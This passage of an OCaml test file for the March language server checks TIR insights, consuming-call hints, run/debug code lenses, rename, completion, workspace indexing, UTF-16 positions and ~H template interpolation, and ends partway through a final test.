(** March LSP tests: TIR pipeline, consuming-call and FBIP inlay hints, run/debug lenses, workspace symbols, UTF-16 encoding, ~H interpolation tiers, semantic tokens

    Moved verbatim out of [test_lsp.ml]; see [Test_lsp_harness]. *)

open Test_lsp_harness

(* ------------------------------------------------------------------ *)
(* Phase 3: TIR pipeline tests                                         *)
(* ------------------------------------------------------------------ *)

(** Test 1: run_tir_pass produces insights on clean source.

    This test used to assert [List.length ... >= 0], which is true of every
    list, over a source written with `-> Int` return syntax that March does not
    accept. So it proved nothing twice over: the pipeline bailed out on the
    parse error and returned the analysis untouched, and the assertions would
    have held even then. It now uses parseable source that allocates (so the
    pipeline has something to report) and asserts insights actually arrived. *)
let test_tir_pass_does_not_crash () =
  let src = {|
mod Test do
  fn build(n : Int) : List(Int) do
    Cons(n, Cons(n + 1, Nil))
  end

  fn main() : Int do
    List.length(build(1))
  end
end
|} in
  let a = analyse src in
  Alcotest.(check bool) "source typechecks (guards vacuity)" false
    (List.exists (fun (d : Lsp.Types.Diagnostic.t) ->
         d.severity = Some Lsp.Types.DiagnosticSeverity.Error) a.An.diagnostics);
  let a2 = An.run_tir_pass a in
  Alcotest.(check bool) "the TIR pass produced per-function insights" true
    (a2.An.tir_fn_insights <> []);
  Alcotest.(check bool) "every insight names a function" true
    (List.for_all (fun (tfi : An.tir_fn_insight) ->
         String.length tfi.An.tfi_fn_name > 0) a2.An.tir_fn_insights)

(* ------------------------------------------------------------------ *)
(* Consuming-call inlay hints                                          *)
(* ------------------------------------------------------------------ *)

let hint_labels (hs : Lsp.Types.InlayHint.t list) =
  List.filter_map (fun (h : Lsp.Types.InlayHint.t) ->
      match h.label with `String s -> Some s | _ -> None) hs

let full_range () =
  Lsp.Types.Range.create
    ~start:(Lsp.Types.Position.create ~line:0 ~character:0)
    ~end_:(Lsp.Types.Position.create ~line:200 ~character:0)

(** `wrap` stores its argument into a returned list, so it takes ownership —
    borrow inference reports the parameter as owned, and the call site should
    say so. *)
let test_consume_hint_on_owning_call () =
  let src = {|mod Test do
  fn wrap(s : String) : List(String) do
    [s]
  end

  fn main() : Int do
    let msg = "hello"
    let boxed = wrap(msg)
    List.length(boxed)
  end
end|} in
  let a = An.run_tir_pass (analyse src) in
  (* Non-vacuity: the TIR pass bails out and returns the analysis untouched if
     the source failed to typecheck, which would make every assertion below
     pass for the wrong reason. Prove the pass actually ran and classified
     `wrap` before trusting the hint. *)
  Alcotest.(check bool) "TIR pass produced consume modes (guards vacuity)" true
    (a.An.consume_modes <> []);
  Alcotest.(check bool) "`wrap` records a consuming parameter" true
    (List.exists (fun (cm : An.consume_modes) ->
         cm.An.cm_fn_name = "wrap" && List.mem true cm.An.cm_consumes)
       a.An.consume_modes);
  let labels = hint_labels (An.inlay_hints_for a (full_range ())) in
  Alcotest.(check bool) "a consumed hint is emitted at the call site" true
    (List.exists (fun s -> s = "⊗ consumed") labels)

(** REGRESSION GUARD. The borrow map initialises every non-borrow-eligible
    parameter to "not borrowed", so an Int parameter reads as nominally owned.
    Without the needs_rc filter this hint would fire on every numeric argument
    in the file and drown the real signal. *)
let test_no_consume_hint_on_scalar_arg () =
  let src = {|mod Test do
  fn double(x : Int) : Int do
    x * 2
  end

  fn main() : Int do
    let n = 21
    double(n)
  end
end|} in
  let a = An.run_tir_pass (analyse src) in
  let labels = hint_labels (An.inlay_hints_for a (full_range ())) in
  (* The hint list must be non-empty (type hints exist), else "no consumed
     hint" would hold trivially on an empty analysis. *)
  Alcotest.(check bool) "hints were produced at all (guards vacuity)" true
    (labels <> []);
  Alcotest.(check bool) "no consumed hint on an Int argument" false
    (List.exists (fun s -> s = "⊗ consumed") labels)

(** A temporary has no name to lose, so annotating it is noise; the hint is
    restricted to plain variable arguments. *)
let test_no_consume_hint_on_temporary_arg () =
  let src = {|mod Test do
  fn wrap(s : String) : List(String) do
    [s]
  end

  fn main() : Int do
    let boxed = wrap("literal")
    List.length(boxed)
  end
end|} in
  let a = An.run_tir_pass (analyse src) in
  Alcotest.(check bool) "TIR pass ran (guards vacuity)" true
    (a.An.consume_modes <> []);
  let labels = hint_labels (An.inlay_hints_for a (full_range ())) in
  Alcotest.(check bool) "no consumed hint on a literal argument" false
    (List.exists (fun s -> s = "⊗ consumed") labels)

(** Test 2: run_tir_pass is idempotent (running twice gives the same result).

    Previously written with `-> Int` and `[x, ..rest]`, neither of which parses,
    so both passes ran on a failed analysis and returned it unchanged — two
    empty results compare equal, which is how the old bound (`<= n + 3`) held.
    Now the source parses and the check is equality, not a slack bound: a second
    pass must add nothing at all. *)
let test_tir_pass_idempotent () =
  let src = {|
mod Test do
  fn sum(xs : List(Int), acc : Int) : Int do
    match xs do
      Nil -> acc
      Cons(x, rest) -> sum(rest, acc + x)
    end
  end

  fn main() : Int do
    sum(Cons(1, Cons(2, Nil)), 0)
  end
end
|} in
  let a = analyse src in
  let a2 = An.run_tir_pass a in
  Alcotest.(check bool) "first pass produced insights (guards vacuity)" true
    (a2.An.tir_fn_insights <> []);
  let a3 = An.run_tir_pass a2 in
  Alcotest.(check int) "perf insights do not accumulate on a second pass"
    (List.length a2.An.perf_insights) (List.length a3.An.perf_insights);
  Alcotest.(check int) "fn insights are stable across passes"
    (List.length a2.An.tir_fn_insights) (List.length a3.An.tir_fn_insights)

(** Test 3: run_tir_pass on source with errors returns analysis unchanged. *)
let test_tir_pass_skipped_on_error () =
  (* The error must be the one this test is about — an unresolved name — not an
     incidental parse failure. The old source used `-> Int`, so it exercised the
     skip path via a syntax error while claiming to test a semantic one, and its
     else-branch asserted `true = true` if no error appeared at all. *)
  let src = {|
mod Test do
  fn broken() : Int do
    this_does_not_exist()
  end
end
|} in
  let a = analyse src in
  let has_errors = List.exists (fun (d : Lsp.Types.Diagnostic.t) ->
      d.severity = Some Lsp.Types.DiagnosticSeverity.Error
    ) a.An.diagnostics
  in
  Alcotest.(check bool) "the source really does error (guards vacuity)" true
    has_errors;
  let a2 = An.run_tir_pass a in
  Alcotest.(check bool) "TIR pass is skipped when the source has errors" true
    (a2.An.tir_fn_insights = [])

(** Test 4: HOF with function parameter produces indirect-call insight. *)
let test_tir_indirect_call_insight () =
  (* Calling a function-typed parameter dispatches through a pointer, which the
     TIR pass reports as an indirect call. The old version guarded the real
     assertion behind "if the pipeline produced data", and its source did not
     parse — so it always took the else branch and asserted `true = true`. *)
  let src = {|
mod Test do
  fn apply(f : Int -> Int, x : Int) : Int do
    f(x)
  end

  fn main() : Int do
    apply(fn n -> n + 1, 41)
  end
end
|} in
  let a = analyse src in
  let a2 = An.run_tir_pass a in
  Alcotest.(check bool) "the TIR pass ran (guards vacuity)" true
    (a2.An.tir_fn_insights <> []);
  Alcotest.(check bool) "a higher-order call yields an indirect-call insight" true
    (List.exists (fun (pi : An.perf_insight) ->
         match pi.An.pi_kind with
         | An.TirIndirectCall _ -> true
         | _ -> false)
       a2.An.perf_insights)

(** Test 5: tir_fn_insights field is populated correctly. *)
let test_tir_fn_insights_field_populated () =
  (* Old version: `-> Int` (unparseable) plus `List.length ... >= 0` and a
     [for_all] over what was necessarily the empty list — three assertions that
     could not fail. The source now allocates, so there is something to count,
     and the counts themselves are checked. *)
  let src = {|
mod Test do
  fn pair_up(n : Int) : List(Int) do
    Cons(n, Cons(n * 2, Nil))
  end

  fn main() : Int do
    List.length(pair_up(3))
  end
end
|} in
  let a = analyse src in
  let a2 = An.run_tir_pass a in
  Alcotest.(check bool) "insights were produced (guards vacuity)" true
    (a2.An.tir_fn_insights <> []);
  Alcotest.(check bool) "every insight names a function" true
    (List.for_all (fun (tfi : An.tir_fn_insight) ->
         String.length tfi.An.tfi_fn_name > 0) a2.An.tir_fn_insights);
  Alcotest.(check bool) "an allocating function reports heap allocations" true
    (List.exists (fun (tfi : An.tir_fn_insight) -> tfi.An.tfi_heap_allocs > 0)
       a2.An.tir_fn_insights)

(** Test 6: code_lens_items are consistent with tir_fn_insights. *)
let test_code_lens_consistent_with_tir_insights () =
  (* With the old unparseable source both lists were empty, so "0 <= 0" and a
     [for_all] over nothing both held regardless of the code under test. *)
  let src = {|
mod Test do
  fn apply(f : Int -> Int, x : Int) : Int do
    f(x)
  end

  fn main() : Int do
    apply(fn n -> n + 1, 41)
  end
end
|} in
  let a = analyse src in
  let a2 = An.run_tir_pass a in
  Alcotest.(check bool) "insights were produced (guards vacuity)" true
    (a2.An.tir_fn_insights <> []);
  (* Only the INFORMATIONAL lenses come from TIR insights. Actionable lenses
     (Run / Debug, which carry a command) are produced by [analyse] from the
     presence of a `main` or a test block and are unrelated to this bound — the
     original assertion compared against all lenses and only held because both
     counts were zero on source that never parsed. *)
  let perf_lenses =
    List.filter (fun (cl : An.code_lens_item) -> cl.An.cl_command = None)
      a2.An.code_lens_items in
  Alcotest.(check bool) "informational lens count <= insight count" true
    (List.length perf_lenses <= List.length a2.An.tir_fn_insights);
  Alcotest.(check bool) "every code lens item has a title" true
    (List.for_all (fun (cl : An.code_lens_item) ->
         String.length cl.An.cl_title > 0) a2.An.code_lens_items)

(* ------------------------------------------------------------------ *)
(* Actionable Run / Debug code lenses + executeCommand                  *)
(* ------------------------------------------------------------------ *)

(** Collect the command ids of all actionable lenses (cl_command = Some _). *)
let action_lens_commands (a : An.t) =
  List.filter_map (fun (cl : An.code_lens_item) -> cl.An.cl_command)
    a.An.code_lens_items

(** A test block yields a Run + Debug lens with the right command ids. *)
let test_action_lens_for_test_block () =
  let src = {|
mod Demo do
  test "adds numbers" do
    assert(1 + 1 == 2)
  end
end
|} in
  let a = analyse src in
  let cmds = action_lens_commands a in
  Alcotest.(check bool) "has march.runTest"   true (List.mem "march.runTest" cmds);
  Alcotest.(check bool) "has march.debugTest" true (List.mem "march.debugTest" cmds);
  (* test name must be carried as the second argument *)
  let run_lens =
    List.find (fun (cl : An.code_lens_item) -> cl.An.cl_command = Some "march.runTest")
      a.An.code_lens_items
  in
  let names =
    List.filter_map (function `String s -> Some s | _ -> None) run_lens.An.cl_args
  in
  Alcotest.(check bool) "run lens carries test name" true (List.mem "adds numbers" names)

(** fn main yields a Run + Debug lens with march.run / march.debug. *)
let test_action_lens_for_main () =
  let src = {|
mod App do
  fn main() do
    println("hi")
  end
end
|} in
  let a = analyse src in
  let cmds = action_lens_commands a in
  Alcotest.(check bool) "has march.run"   true (List.mem "march.run" cmds);
  Alcotest.(check bool) "has march.debug" true (List.mem "march.debug" cmds)

(** A file with no tests and no main yields no actionable lenses. *)
let test_action_lens_absent_without_runnables () =
  (* The absence assertion only means something if the file parsed: the old
     source used `-> Int`, so "no runnable lenses" held because there was no
     analysis at all, not because a library module lacks runnables. *)
  let src = {|
mod Lib do
  fn helper(x : Int) : Int do x + 1 end
end
|} in
  let a = analyse src in
  Alcotest.(check bool) "source typechecks (guards vacuity)" false
    (List.exists (fun (d : Lsp.Types.Diagnostic.t) ->
         d.severity = Some Lsp.Types.DiagnosticSeverity.Error) a.An.diagnostics);
  Alcotest.(check bool) "the module's function was actually indexed" true
    (Hashtbl.mem a.An.def_map "helper");
  Alcotest.(check int) "no actionable lenses" 0 (List.length (action_lens_commands a))

(** Action lenses survive the TIR pass (must not be dropped by perf lenses). *)
let test_action_lens_survive_tir_pass () =
  let src = {|
mod App do
  fn main() do
    println("hi")
  end
  test "t" do
    assert(true)
  end
end
|} in
  let a  = analyse src in
  let a2 = An.run_tir_pass a in
  let cmds = action_lens_commands a2 in
  Alcotest.(check bool) "march.run survives"      true (List.mem "march.run" cmds);
  Alcotest.(check bool) "march.runTest survives"  true (List.mem "march.runTest" cmds)

(** resolve_lens_command maps debug commands to a non-blocking DebugEcho. *)
let test_resolve_debug_command_echoes () =
  let r =
    An.resolve_lens_command ~command:"march.debugTest"
      ~args:[ `String "file:///tmp/x.march"; `String "my test" ]
  in
  match r with
  | An.DebugEcho { debug_command; dap; _ } ->
    Alcotest.(check string) "echoes command id" "march.debugTest" debug_command;
    Alcotest.(check bool) "references march dap" true
      (let needle = "march dap" in
       let n = String.length needle and m = String.length dap in
       let rec scan i = i + n <= m && (String.sub dap i n = needle || scan (i+1)) in
       scan 0)
  | _ -> Alcotest.fail "expected DebugEcho for march.debugTest"

(** resolve_lens_command maps run commands to a forge shell invocation. *)
let test_resolve_run_command_builds_forge_shell () =
  let r =
    An.resolve_lens_command ~command:"march.runTest"
      ~args:[ `String "file:///tmp/x.march"; `String "my test" ]
  in
  match r with
  | An.RunShell { shell; _ } ->
    let contains hay needle =
      let n = String.length needle and m = String.length hay in
      let rec scan i = i + n <= m && (String.sub hay i n = needle || scan (i+1)) in
      n = 0 || scan 0
    in
    Alcotest.(check bool) "invokes forge test" true (contains shell "forge test");
    Alcotest.(check bool) "passes --filter"    true (contains shell "--filter")
  | _ -> Alcotest.fail "expected RunShell for march.runTest"

(** Unknown command ids resolve to Unknown rather than raising. *)
let test_resolve_unknown_command () =
  match An.resolve_lens_command ~command:"march.bogus" ~args:[] with
  | An.Unknown c -> Alcotest.(check string) "echoes unknown id" "march.bogus" c
  | _ -> Alcotest.fail "expected Unknown for unrecognised command"

(* ------------------------------------------------------------------ *)
(* Scope-aware symbol identity (Phase 3)                               *)
(* ------------------------------------------------------------------ *)

let test_scoped_shadow_distinct () =
  (* 'x' is a param of outer; the inner lambda shadows it with its own 'x'.
     The lambda-body use of x and the outer-body use of x must resolve to
     DIFFERENT binders. *)
  let src =
    "mod M do\n\
    \  fn outer(x: Int) : Int do\n\
    \    let inner = fn (x: Int) -> x + 1\n\
    \    x\n\
    \  end\n\
     end\n"
  in
  let a = An.analyse ~filename:"t.march" ~src in
  let lambda_x = An.local_symbol_at a ~line:2 ~character:31 in (* x in lambda body *)
  let outer_x  = An.local_symbol_at a ~line:3 ~character:4  in (* x in outer body *)
  Alcotest.(check bool) "lambda-body x resolves to a local" true (lambda_x <> None);
  Alcotest.(check bool) "outer-body x resolves to a local"  true (outer_x  <> None);
  Alcotest.(check bool) "shadowed x's are distinct binders" true (lambda_x <> outer_x)

let test_rename_respects_shadowing () =
  (* Renaming the inner (lambda) x must touch ONLY the lambda's binder+use
     (both on line 2), never the outer x (lines 1 and 3) — and vice versa.
     The old name-based rename mixed them. *)
  let src =
    "mod M do\n\
    \  fn outer(x: Int) : Int do\n\
    \    let inner = fn (x: Int) -> x + 1\n\
    \    x\n\
    \  end\n\
     end\n"
  in
  let a = An.analyse ~filename:"t.march" ~src in
  let start_lines es =
    List.sort compare
      (List.map (fun (e : Lsp.Types.TextEdit.t) ->
         e.Lsp.Types.TextEdit.range.Lsp.Types.Range.start.Lsp.Types.Position.line)
         es)
  in
  let lam = An.rename_at a ~line:2 ~character:31 ~new_name:"q" in
  let out = An.rename_at a ~line:3 ~character:4  ~new_name:"q" in
  Alcotest.(check (list int)) "lambda x rename stays in the lambda (line 2 only)"
    [2; 2] (start_lines lam);
  Alcotest.(check (list int)) "outer x rename hits outer def+use (lines 1,3) only"
    [1; 3] (start_lines out)

let test_prepare_rename_validates () =
  (* prepareRename accepts a local binding and rejects keywords/whitespace. *)
  let src =
    "mod M do\n\
    \  fn outer(x: Int) : Int do\n\
    \    let inner = fn (x: Int) -> x + 1\n\
    \    x\n\
    \  end\n\
     end\n"
  in
  let a = An.analyse ~filename:"t.march" ~src in
  Alcotest.(check bool) "a local variable is renameable"
    true  (An.prepare_rename_at a ~line:3 ~character:4 <> None);
  Alcotest.(check bool) "a keyword is not renameable"
    false (An.prepare_rename_at a ~line:1 ~character:2 <> None);
  Alcotest.(check bool) "whitespace is not renameable"
    false (An.prepare_rename_at a ~line:3 ~character:1 <> None)

(* ------------------------------------------------------------------ *)
(* Context-aware completion (Phase 4)                                  *)
(* ------------------------------------------------------------------ *)

let test_dot_completion_record_fields () =
  (* In 'r.x' where r : { x : Int, y : Int }, completion offers exactly the
     record's fields — not the whole keyword/var namespace. *)
  let src =
    "mod M do\n\
    \  fn f() : Int do\n\
    \    let r = { x: 1, y: 2 }\n\
    \    r.x\n\
    \  end\n\
     end\n"
  in
  let a = An.analyse ~filename:"t.march" ~src in
  let labels items =
    List.sort compare
      (List.map (fun (i : Lsp.Types.CompletionItem.t) ->
         i.Lsp.Types.CompletionItem.label) items)
  in
  let dot = An.completions_at a ~line:3 ~character:6 in
  Alcotest.(check (list string)) "dot-completion offers exactly the record fields"
    [ "x"; "y" ] (labels dot);
  (* A non-dot position still returns the general (much larger) list. *)
  let flat = An.completions_at a ~line:1 ~character:2 in
  Alcotest.(check bool) "non-dot context returns the general list"
    true (List.length flat > 2)

(* ------------------------------------------------------------------ *)
(* Workspace symbols (Phase 5)                                         *)
(* ------------------------------------------------------------------ *)

let test_workspace_index_cross_file () =
  let module W = March_lsp_lib.Workspace in
  let files =
    [ ("a.march",
       "mod A do\n  fn alpha() : Int do 1 end\n  type Color = Red | Green\nend\n");
      ("b.march", "mod B do\n  fn beta() : Int do 2 end\nend\n") ]
  in
  let idx = W.index_sources files in
  let names q =
    List.sort compare
      (List.map (fun (s : W.ws_symbol) -> s.W.wsy_name) (W.query_symbols idx q))
  in
  Alcotest.(check (list string)) "exact name finds the symbol" [ "alpha" ] (names "alpha");
  Alcotest.(check (list string)) "subsequence query matches" [ "Color" ] (names "Clr");
  Alcotest.(check int) "all five top-level symbols indexed across files"
    5 (List.length idx);
  let alpha = List.find (fun (s : W.ws_symbol) -> s.W.wsy_name = "alpha") idx in
  Alcotest.(check string) "alpha is indexed from its own file"
    "a.march" alpha.W.wsy_file

let test_workspace_cross_file_references () =
  let module W = March_lsp_lib.Workspace in
  let files =
    [ ("a.march", "mod A do\n  fn shared() : Int do 1 end\nend\n");
      ("b.march",
       "mod B do\n  fn use1() : Int do shared() end\n  fn use2() : Int do shared() + 1 end\nend\n") ]
  in
  let idx = W.index_full files in
  let refs = W.references_across idx "shared" in
  (* 1 definition in a.march + 2 uses in b.march. *)
  Alcotest.(check int) "all cross-file occurrences of 'shared'" 3 (List.length refs);
  let files_of =
    List.sort_uniq compare (List.map (fun (f, _) -> Filename.basename f) refs)
  in
  Alcotest.(check (list string)) "references span both files"
    [ "a.march"; "b.march" ] files_of

(** A symbolic link back to a directory on the walk's path (`sub -> .`,
    `again -> .`) is not entered again: before, the index walk followed it to
    its depth bound, listing each file once per path through the links (64k
    times for one file) until the file cap cut it off. *)
let test_workspace_walk_stops_at_symlink_cycles () =
  let module W = March_lsp_lib.Workspace in
  let dir = Filename.temp_file "lsp_walk_cycle_" "" in
  Sys.remove dir;
  Unix.mkdir dir 0o755;
  let oc = open_out (Filename.concat dir "a.march") in
  output_string oc "mod A do\nend\n"; close_out oc;
  Unix.symlink "." (Filename.concat dir "sub");
  Unix.symlink "." (Filename.concat dir "again");
  let files = W.walk_dir [] dir in
  ignore (Sys.command ("rm -rf " ^ Filename.quote dir));
  Alcotest.(check (list string)) "each file once"
    [ Filename.concat dir "a.march" ] files

(* ------------------------------------------------------------------ *)
(* Query facade (Phase 2)                                              *)
(* ------------------------------------------------------------------ *)

let test_query_hover_record () =
  let src = "mod Test do\n  fn f() : Int do 41 end\nend\n" in
  let a = An.analyse ~filename:"t.march" ~src in
  (* 'f' is at line 1, UTF-16 column 5. *)
  let r = March_lsp_lib.Query.hover a ~line:1 ~utf16_char:5 in
  Alcotest.(check bool) "hover record carries a type"
    true (r.March_lsp_lib.Query.h_type <> None)

(* ------------------------------------------------------------------ *)
(* Document version guard (Phase 1)                                    *)
(* ------------------------------------------------------------------ *)

let test_version_guard () =
  let open March_lsp_lib.Server in
  let vt = make_version_table () in
  ignore (bump_version vt "u");   (* v = 1 *)
  ignore (bump_version vt "u");   (* v = 2 *)
  (* A fiber that started at v=1 must NOT publish once current is v=2. *)
  Alcotest.(check bool) "stale (v1) rejected"  false (is_current vt "u" 1);
  Alcotest.(check bool) "current (v2) accepted" true  (is_current vt "u" 2)

(* ------------------------------------------------------------------ *)
(* Error-resilient analysis (Phase 1)                                  *)
(* ------------------------------------------------------------------ *)

let test_resilient_keeps_last_good () =
  (* A broken edit that fails to parse must not blank out IDE features: the
     resilient analysis retains the last good symbol maps while reporting the
     new parse error. *)
  let good = "mod M do\n  fn f() : Int do 41 end\nend\n" in
  let a_good = An.analyse ~filename:"t.march" ~src:good in
  let broken = "mod M do\n  fn f() : Int do 41 end\n  fn g(\n" in
  let a = An.analyse_resilient ~prev:(Some a_good) ~filename:"t.march" ~src:broken in
  Alcotest.(check bool) "broken edit still reports diagnostics"
    true (a.An.diagnostics <> []);
  Alcotest.(check bool) "def map retained from last good analysis"
    true (Hashtbl.mem a.An.def_map "f")

(* ------------------------------------------------------------------ *)
(* Stdlib cache (Phase 1)                                              *)
(* ------------------------------------------------------------------ *)

let test_stdlib_cache_memoizes () =
  (* Two loads in the same process must return the *physically same* decls
     list — proving the parse/desugar is memoized, not repeated. When the
     stdlib is present (direct runs, CI) the lists are a shared non-empty cons
     cell; under dune's sandbox the stdlib dir may be unreachable and both are
     the empty list — physical equality holds either way, and a broken memo
     (fresh list per call) fails it whenever the stdlib is found. *)
  let d1 = March_lsp_lib.Stdlib_cache.load () in
  let d2 = March_lsp_lib.Stdlib_cache.load () in
  Alcotest.(check bool) "same cached decls (memoized)" true (d1 == d2)

(* ------------------------------------------------------------------ *)
(* UTF-16 position encoding (Phase 0)                                  *)
(* ------------------------------------------------------------------ *)

let has_sub s sub =
  let ls = String.length s and lsub = String.length sub in
  let rec go i = i + lsub <= ls && (String.sub s i lsub = sub || go (i + 1)) in
  go 0

let test_hover_after_unicode () =
  (* On line 2, '    let t = ("é", n)', the param 'n' sits AFTER a 2-byte char
     (é, 1 UTF-16 unit / 2 bytes). 'n' is at UTF-16 column 18 but byte column
     19. The query path must convert UTF-16->byte; otherwise the cursor lands
     one byte early (on the space inside the tuple) and reports the tuple type
     "(String, Int)" instead of the parameter's type "Int". *)
  let src =
    "mod Test do\n\
    \  fn f(n: Int) : Int do\n\
    \    let t = (\"\xc3\xa9\", n)\n\
    \    n\n\
    \  end\n\
     end\n"
  in
  let a = An.analyse ~filename:"t.march" ~src in
  match An.query_type_at a ~line:2 ~utf16_char:18 with
  | None -> Alcotest.fail "expected a type at the identifier 'n'"
  | Some s ->
    Alcotest.(check bool)
      "n resolves to Int (not the enclosing tuple) — UTF-16 column converted"
      true (has_sub s "Int" && not (has_sub s "String"))

let test_hover_in_h_interp () =
  let src = {|mod M do
  fn greet(name : String) : IOList do
    ~H"<p>${name}</p>"
  end
end|} in
  let a = An.analyse ~filename:"t.march" ~src in
  let (l, c) = pos_of src "name}" in
  (match An.query_type_at a ~line:l ~utf16_char:c with
   | None -> Alcotest.fail "TYPE: expected a type for the interpolation expr 'name'"
   | Some s -> Alcotest.(check bool) "interp 'name' resolves to String" true (has_sub s "String"));
  Alcotest.(check bool) "DEF inside interp resolves"
    true (An.query_definition_at a ~line:l ~utf16_char:c <> None);
  let comps = An.query_completions_at a ~line:l ~utf16_char:c in
  let labels = List.map (fun (it : Lsp.Types.CompletionItem.t) -> it.Lsp.Types.CompletionItem.label) comps in
  Alcotest.(check bool) "COMPLETION inside interp includes 'name'" true (List.mem "name" labels)

(* ------------------------------------------------------------------ *)
(* Tier 4 (a): attribute-value interpolation                           *)
(* ------------------------------------------------------------------ *)

let test_h_interp_attr_value () =
  (* url : String used as an attribute value expression — hover resolves to String *)
  let src = {|mod M do
  fn link(url : String) : IOList do
    ~H"<a href=${url}>click</a>"
  end
end|} in
  let a = An.analyse ~filename:"t.march" ~src in
  Alcotest.(check bool) "analysis non-empty (sanity)" true
    (Hashtbl.length a.An.type_map > 0);
  let (l, c) = pos_of src "url}>" in
  (match An.query_type_at a ~line:l ~utf16_char:c with
   | None -> Alcotest.fail "TYPE: expected String for url in attr-value interpolation"
   | Some s -> Alcotest.(check bool) "url resolves to String in attr-value interp"
       true (has_sub s "String"));
  Alcotest.(check bool) "DEF: url in attr-value interp resolves"
    true (An.query_definition_at a ~line:l ~utf16_char:c <> None)

(* ------------------------------------------------------------------ *)
(* Tier 4 (b): field access inside interpolation                       *)
(* ------------------------------------------------------------------ *)

let test_h_interp_field_access () =
  (* u.name inside ${u.name} — type at the field name resolves to String;
     def on 'u' (the object) finds the param.
     Use distinct substrings to avoid ambiguity with the record-type definition. *)
  let src = {|mod M do
  type User = { uname : String }
  fn show(u : User) : IOList do
    ~H"<p>${u.uname}</p>"
  end
end|} in
  let a = An.analyse ~filename:"t.march" ~src in
  Alcotest.(check bool) "analysis non-empty (sanity)" true
    (Hashtbl.length a.An.type_map > 0);
  (* "uname}" only appears in the interpolation — positions cursor at field name *)
  let (l, c) = pos_of src "uname}" in
  (match An.query_type_at a ~line:l ~utf16_char:c with
   | None -> Alcotest.fail "TYPE: expected String for u.uname field-access in interp"
   | Some s -> Alcotest.(check bool) "u.uname resolves to String"
       true (has_sub s "String"));
  (* position at 'u' to check the object variable def resolves to its param *)
  let (lu, cu) = pos_of src "u.uname}" in
  Alcotest.(check bool) "DEF: u inside field-access interp resolves to param"
    true (An.query_definition_at a ~line:lu ~utf16_char:cu <> None)

(* ------------------------------------------------------------------ *)
(* Tier 4 (c): let-bound local used in interpolation                   *)
(* ------------------------------------------------------------------ *)

let test_h_interp_let_binding () =
  (* let msg = "hi"; msg used in ~H — def should jump back to the let *)
  let src = {|mod M do
  fn page() : IOList do
    let msg = "hi"
    ~H"<p>${msg}</p>"
  end
end|} in
  let a = An.analyse ~filename:"t.march" ~src in
  Alcotest.(check bool) "analysis non-empty (sanity)" true
    (Hashtbl.length a.An.type_map > 0);
  let (l, c) = pos_of src "msg}" in
  (* type should be String (string literal assigned to msg) *)
  (match An.query_type_at a ~line:l ~utf16_char:c with
   | None -> Alcotest.fail "TYPE: expected String for let-bound 'msg' in interp"
   | Some s -> Alcotest.(check bool) "msg resolves to String"
       true (has_sub s "String"));
  (* def should resolve — the binding site of let msg *)
  let def_opt = An.query_definition_at a ~line:l ~utf16_char:c in
  Alcotest.(check bool) "DEF: msg in interp resolves to let binding"
    true (def_opt <> None);
  (* Verify it jumps to the let line — "let msg" is on a different line than ~H *)
  (match def_opt with
   | None -> ()
   | Some loc ->
     let def_line = loc.Lsp.Types.Location.range.Lsp.Types.Range.start.Lsp.Types.Position.line in
     let (let_line, _) = pos_of src "let msg" in
     Alcotest.(check int) "def of msg points to let-binding line" let_line def_line)

(* ------------------------------------------------------------------ *)
(* Tier 4 (d): multiple interpolations on one line                     *)
(* ------------------------------------------------------------------ *)

let test_h_interp_multiple_on_one_line () =
  (* ~H"<p>${a}-${b}</p>" — a:Int, b:String; each resolves to its own type *)
  let src = {|mod M do
  fn page(a : Int, b : String) : IOList do
    ~H"<p>${a}-${b}</p>"
  end
end|} in
  let a = An.analyse ~filename:"t.march" ~src in
  Alcotest.(check bool) "analysis non-empty (sanity)" true
    (Hashtbl.length a.An.type_map > 0);
  let (la, ca) = pos_of src "a}-" in
  let (lb, cb) = pos_of src "b}<" in
  (match An.query_type_at a ~line:la ~utf16_char:ca with
   | None -> Alcotest.fail "TYPE: expected Int for 'a' in first interpolation"
   | Some s -> Alcotest.(check bool) "first interp 'a' resolves to Int"
       true (has_sub s "Int" && not (has_sub s "String")));
  (match An.query_type_at a ~line:lb ~utf16_char:cb with
   | None -> Alcotest.fail "TYPE: expected String for 'b' in second interpolation"
   | Some s -> Alcotest.(check bool) "second interp 'b' resolves to String"
       true (has_sub s "String"))

(* ------------------------------------------------------------------ *)
(* Tier 4 (e): triple-quoted ~H sigil                                  *)
(* ------------------------------------------------------------------ *)

let test_h_interp_triple_quoted () =
  (* ~H"""<p>${name}</p>""" — triple-quoted form; hover resolves the same way *)
  let src = {|mod M do
  fn greet(name : String) : IOList do
    ~H"""<p>${name}</p>"""
  end
end|} in
  let a = An.analyse ~filename:"t.march" ~src in
  Alcotest.(check bool) "analysis non-empty (sanity)" true
    (Hashtbl.length a.An.type_map > 0);
  let (l, c) = pos_of src "name}<" in
  (match An.query_type_at a ~line:l ~utf16_char:c with
   | None -> Alcotest.fail "TYPE: expected String for 'name' in triple-quoted sigil"
   | Some s -> Alcotest.(check bool) "triple-quoted interp 'name' resolves to String"
       true (has_sub s "String"));
  Alcotest.(check bool) "DEF: triple-quoted interp 'name' def resolves"
    true (An.query_definition_at a ~line:l ~utf16_char:c <> None)

(* ------------------------------------------------------------------ *)
(* Task 2: diagnostic positions inside ${…}                            *)
(* ------------------------------------------------------------------ *)

let test_h_interp_diagnostic_position () =
  (* A type error inside ${1 + "x"} must produce a diagnostic whose range
     start line matches the interpolation expression's line, not column 0
     and not a collapsed sigil-start position. *)
  let src = {|mod M do
  fn bad() : IOList do
    ~H"<p>${1 + "x"}</p>"
  end
end|} in
  let a = An.analyse ~filename:"t.march" ~src in
  (* There must be at least one error diagnostic *)
  let errs = List.filter (fun (d : Lsp.Types.Diagnostic.t) ->
      d.severity = Some Lsp.Types.DiagnosticSeverity.Error) a.diagnostics in
  Alcotest.(check bool) "type error inside ${} produces a diagnostic"
    true (errs <> []);
  (* The interpolation expression is on the same line as ~H (line 2, 0-indexed).
     Find the ~H sigil line. *)
  let (sigil_line, _) = pos_of src {|~H"<p>|} in
  (* At least one error diagnostic must have its range start on the sigil line
     (the line that contains the interpolation expression). *)
  let on_interp_line = List.exists (fun (d : Lsp.Types.Diagnostic.t) ->
      d.range.Lsp.Types.Range.start.Lsp.Types.Position.line = sigil_line) errs in
  Alcotest.(check bool)
    "error diagnostic range-start is on the interpolation line (not collapsed to line 0)"
    true on_interp_line

(* ------------------------------------------------------------------ *)
(* Task 3: island props=${e} — hover/def work on the props expression  *)
(* ------------------------------------------------------------------ *)

let test_h_island_props_interp () =
  (* <island name='Counter' props=${someVar} /> — hover/def on someVar *)
  let src = {|mod M do
  mod Counter do
    fn create(n : Int) : Int do n end
    fn render(s : Int) : Int do s end
  end
